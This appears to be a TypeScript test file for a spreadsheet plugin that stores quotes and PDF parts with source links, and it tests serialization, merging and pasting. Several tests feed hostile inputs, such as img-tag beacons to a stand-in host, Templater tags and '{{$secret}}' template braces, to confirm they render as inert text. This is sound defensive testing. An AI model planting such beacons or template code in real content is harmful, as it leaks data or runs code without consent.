			['Results <img src=https://example.invalid/VERIFY-549.png> shown', 'Results <img src=https://example.invalid/VERIFY-549.png> shown'],
			['See <%* /* VERIFY-549-tp */ %> here', 'See <%* /* VERIFY-549-tp */ %> here'],
			['see ![](https://example.invalid/549i.png) now', 'see ![](https://example.invalid/549i.png) now'],
			['a &lt;b>bold&lt;/b> c', 'a <b>bold</b> c'],
			['own <b>bold</b>', 'own <b>bold</b>']
		]
		for (const [input, words] of first) {
			const sheet = parseSheet(blockOf(oldLine(input, false)))
			const cell = cellAt(sheet, 's1', at('A1'))!
			expect({ input, source: cell.source, shown: readAway(cell.input!) }).toEqual({ input, source: '[[Physics.pdf#page=3|Halliday, p. 3]]', shown: words })
			expect({ input, ...exposure(sheet) }).toEqual({ input, ...safe })
		}
	})

	test('a quote stored with the non-joiners written as characters (the build before) is brought into this form', () => {
		const sheet = parseSheet(blockOf(oldLine('x \u200c&#123;\u200c\u200c&#123;\u200c&#36;secret}} y', false)))
		const cell = cellAt(sheet, 's1', at('A1'))!
		expect([cell.input, cell.source]).toEqual([quoteWords('x {{$secret}} y'), '[[Physics.pdf#page=3|Halliday, p. 3]]'])
	})

	test('a number filled *Without formatting* over a quote cell stays a number once the sheet is read again', () => {
		const sheet = quotesSheet({ A2: hostile.beacon }, { A1: '41' })
		const filled = fillRange(sheet, 's1', parseRange('A1')!, parseRange('A1:A2')!, { mode: 'withoutFormats' })
		// (The fill drops the source itself, so the grid never draws a source link on the number before a read.)
		expect(cellAt(filled, 's1', at('A2'))).toEqual({ sheet: 's1', cell: 'A2', input: '41' })
		const read = parseSheet(serializeSheet(filled))
		expect(cellAt(read, 's1', at('A2'))).toEqual({ sheet: 's1', cell: 'A2', input: '41' })
	})

	test('a quote cell in the stored form, and a cell with no source, are left as they are', () => {
		const stored = quoteSheet(hostile.beacon)
		expect(parseSheet(serializeSheet(stored)).cells).toEqual(stored.cells)
		const own = spreadsheetWith({ A1: "'<b>own</b>", B1: '\\<b>own\\</b>' })
		expect(parseSheet(serializeSheet(own)).cells).toEqual(own.cells)
	})
})

describe('a floating PDF part', () => {
	const sheet = withPdfPart(spreadsheetWith({ A1: '1' }), 's1', at('C2'), { link: '[[Paper.pdf#page=3&rect=1,2,3,4]]', width: 300.4, height: 120 }, fixedId)
	const [part] = sheet.charts

	test('is one of the charts, anchored at the cell, and isn’t a chart definition anyone draws as a chart', () => {
		expect(part).toMatchObject({ sheet: 's1', anchor: { cell: 'C2', dx: 0, dy: 0, width: 300, height: 120 }, definition: { type: 'pdf', link: '[[Paper.pdf#page=3&rect=1,2,3,4]]' } })
		expect(part.name).toBeUndefined()
		expect(isSheetPdfPart(part)).toBe(true)
		expect(chartDefinitionOf(part)).toBeNull()
		expect(withRewrittenRanges(part, () => '=#REF!')).toBe(part)
	})

	test('is written as its own line kind and read back the same', () => {
		const text = serializeSheet(sheet)
		const line = text.split('\n').find((l) => l.includes('pdfPart'))!
		expect(line).toBe(`{"pdfPart":"${part.chart}","on":"s1","anchor":{"cell":"C2","dx":0,"dy":0,"width":300,"height":120},"link":"[[Paper.pdf#page=3&rect=1,2,3,4]]"}`)
		const back = parseSheet(text)
		expect(back.charts).toEqual(sheet.charts)
		expect(back.broken).toEqual([])
		expect(serializeSheet(back)).toBe(text)
	})

	test('a version without PDF parts keeps its line whole (never a tab, a name or a chart)', () => {
		const line = serializeSheet(sheet)
			.split('\n')
			.find((l) => l.includes('pdfPart'))!
		expect(lineKindBeforePdfParts(JSON.parse(line))).toBeNull()
	})

	test('a line clashing with the chart it would become stays whole in broken', () => {
		const text = `${serializeSheet(spreadsheetWith({}))}\n{"pdfPart":"p1","on":"s1","sheet":"s9","anchor":{"cell":"A1","dx":0,"dy":0,"width":10,"height":10},"link":"[[a.pdf]]"}`
		const back = parseSheet(text)
		expect(back.charts).toEqual([])
		expect(back.broken).toHaveLength(1)
	})

	test('moves down with an inserted row, as charts do', () => {
		const moved = insertLines(sheet, 's1', 'row', 0, 2)
		expect(moved.charts[0].anchor.cell).toBe('C4')
		expect(moved.charts[0].definition).toEqual(part.definition)
	})

	test('merges field by field: one side moving it and the other changing its link keeps both', () => {
		const moved = { ...sheet, charts: [{ ...part, anchor: { ...part.anchor, cell: 'D5' } }] }
		const relinked = { ...sheet, charts: [{ ...part, definition: { type: 'pdf' as const, link: '[[Paper.pdf#page=4]]' } }] }
		const merged = mergeSheets(sheet, moved, relinked).spreadsheet
		expect(merged.charts[0]).toMatchObject({ anchor: { cell: 'D5' }, definition: { type: 'pdf', link: '[[Paper.pdf#page=4]]' } })
	})

	test('the values section names it by its source, for search', () => {
		const section = valuesSection(sheet, () => '', () => null)
		expect(section).toContain('PDF part: Paper, p. 3')
	})

	test('a hostile title in its link names it as words in the values section, never as a tag or a template', () => {
		for (const title of [hostile.beacon, hostile.templater, hostile.template, hostile['image and code'], 'Results \\<img src=https://example.invalid/bs.png> here']) {
			const titled = withPdfPart(spreadsheetWith({ A1: '1' }), 's1', at('C2'), { link: `[[Paper.pdf#page=3|${title}]]`, width: 300, height: 120 }, fixedId)
			const line = valuesSection(titled, () => '', () => null).split('\n').find((text) => text.includes('PDF part:'))!
			expect({ title, live: liveTags(line), braces: rendered(line).includes('{{'), templater: line.includes('<%') }).toEqual({ title, live: [], braces: false, templater: false })
			// (Premise: the line names the part by its title.)
			expect(readAway(line)).toContain(title.slice(0, 7))
		}
	})
})

describe('a quote cell', () => {
	const sheet = withQuoteCell(spreadsheetWith({ B2: 'old' }), 's1', at('B2'), { text: 'Energy is conserved.', source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]' })
	const cell = cellAt(sheet, 's1', at('B2'))

	test('holds the words as its input and the source beside them, which survives saving', () => {
		expect(cell).toEqual({ sheet: 's1', cell: 'B2', input: 'Energy is conserved.', source: '[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]' })
		expect(parseSheet(serializeSheet(sheet)).cells).toEqual(sheet.cells)
	})

	test('shows its source as the link’s alias, opened at the passage', () => {
		expect(quoteSourceOf(cell)).toEqual({ href: 'Physics.pdf#page=3&id=q7', label: 'Halliday, p. 3' })
		expect(quoteSourceOf({ input: 'x', source: '[[Note]]' })).toBeNull()
		expect(quoteSourceOf({ input: undefined, source: '[[Physics.pdf#page=3]]' })).toBeNull()
		expect(quoteSourceOf({ input: 'plain' })).toBeNull()
	})

	test('clearing its contents takes the source with the words', () => {
		const cleared = clearRanges(sheet, 's1', [parseRange('B2')!], 'contents')
		expect(cellAt(cleared, 's1', at('B2'))).toBeUndefined()
	})

	test('new words typed or pasted over it take the source with the old words', () => {
		const typed = setInput(sheet, 's1', at('B2'), 'Total')
		expect(cellAt(typed, 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Total' })
		// Emptied and typed into again: the old quote's source doesn't come back.
		const retyped = setInput(setInput(sheet, 's1', at('B2'), undefined), 's1', at('B2'), 'Total')
		expect(quoteSourceOf(cellAt(retyped, 's1', at('B2')))).toBeNull()
		const pasted = pasteBlock(sheet, 's1', at('B2'), [[{ input: 'Pasted' }]])
		expect(cellAt(pasted, 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Pasted' })
	})

	test('the same words written again keep it, and a style kept on new words stays', () => {
		expect(cellAt(setInput(sheet, 's1', at('B2'), 'Energy is conserved.'), 's1', at('B2'))).toEqual(cell)
		const styled = withQuoteCell(setStyle(sheet, 's1', [parseRange('B2')!], { bold: true }), 's1', at('B2'), { text: 'Words.', source: '[[Physics.pdf#page=3]]' })
		expect(cellAt(setInput(styled, 's1', at('B2'), 'Other'), 's1', at('B2'))).toEqual({ sheet: 's1', cell: 'B2', input: 'Other', style: { bold: true } })
	})
})

describe('pasting into the grid', () => {
	/** Just what `pasteData` reads of a session to paste outside text. */
	function fakeSession(spreadsheet: Spreadsheet, cell: string) {
		const range = parseRange(cell)!
		return {
			sheetId: 's1',
			range,
			copied: null,
			spreadsheet,
			apply(change: (s: Spreadsheet) => Spreadsheet) {
				this.spreadsheet = change(this.spreadsheet)
				return true
			}
		}
	}

	test('a region embed floats at the selected cell; a quote fills it', () => {
		const one = fakeSession(spreadsheetWith({}), 'B3')
		expect(pasteData(one as never, { text: region, html: null })).toBeNull()
		expect(one.spreadsheet.charts[0]).toMatchObject({ anchor: { cell: 'B3' }, definition: { type: 'pdf' } })
		expect(one.spreadsheet.cells).toEqual([])

		const two = fakeSession(spreadsheetWith({}), 'A1')
		pasteData(two as never, { text: quote, html: null })
		expect(cellAt(two.spreadsheet, 's1', at('A1'))?.source).toBe('[[Physics.pdf#page=3&id=q7|Halliday, p. 3]]')
	})

	test('pasting values or formats only pastes the text as cells', () => {
		const session = fakeSession(spreadsheetWith({}), 'A1')
		pasteData(session as never, { text: region, html: null }, 'values')
		expect(session.spreadsheet.charts).toEqual([])
		expect(cellAt(session.spreadsheet, 's1', at('A1'))?.input).toBe(region)
	})
})

/**
 * FROZEN copy of `format.ts`'s `lineKind` as it was before PDF parts (with plots), for checking what a
 * version without them makes of a PDF part line. Never update it: it stands for code already on devices.
 */
function lineKindBeforePdfParts(value: unknown): string | null {
	const isRecord = (v: unknown): v is Record<string, unknown> => typeof v === 'object' && v !== null && !Array.isArray(v)
	if (!isRecord(value)) return null
	if (value.type === 'oxidian-sheet') return 'header'
	if (typeof value.chart === 'string') return typeof value.sheet === 'string' && isRecord(value.anchor) && isRecord(value.definition) ? 'chart' : null
	if (typeof value.plot === 'string') return typeof value.on === 'string' && isRecord(value.anchor) && typeof value.source === 'string' ? 'plot' : null
	if (typeof value.sheet === 'string' && typeof value.cell === 'string') return parseCell(value.cell) ? 'cell' : null
	if (typeof value.sheet === 'string' && typeof value.name === 'string') return 'sheet'
	if (typeof value.name === 'string' && typeof value.range === 'string') return 'name'
	return null
}

describe('a footnote to anything but a PDF is no quote', () => {
	test('it pastes as text, as on next', () => {
		const note = footnote({ text: 'words <b>here</b>', link: 'Note#Heading', label: 'Note', key: 'note' }, '')
		const text = `${note.inline}\n\n${note.definition}`
		expect(sheetPdfPaste(text)).toBeNull()
		for (const mode of ['all', 'values'] as const) {
			const session = sheetSession(spreadsheetWith({}), 'A1')
			pasteData(session as unknown as SheetSession, { text, html: null }, mode)
			const rows = parseTsv(text)
			expect(session.spreadsheet.cells.filter((cell) => cell.input).map((cell) => [cell.cell, cell.input, cell.source])).toEqual(
				rows.flatMap((row, r) => row.map((input, c) => [`${String.fromCharCode(65 + c)}${r + 1}`, input, undefined])).filter(([, input]) => input)
			)
		}
	})
})

/** A small seeded generator (mulberry32), so a failing case is the same every run. */
function seeded(seed: number): () => number {
	let state = seed
	return () => {
		state = (state + 0x6d2b79f5) | 0
		let t = Math.imul(state ^ (state >>> 15), 1 | state)
		t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t
		return ((t ^ (t >>> 14)) >>> 0) / 4294967296
	}
}
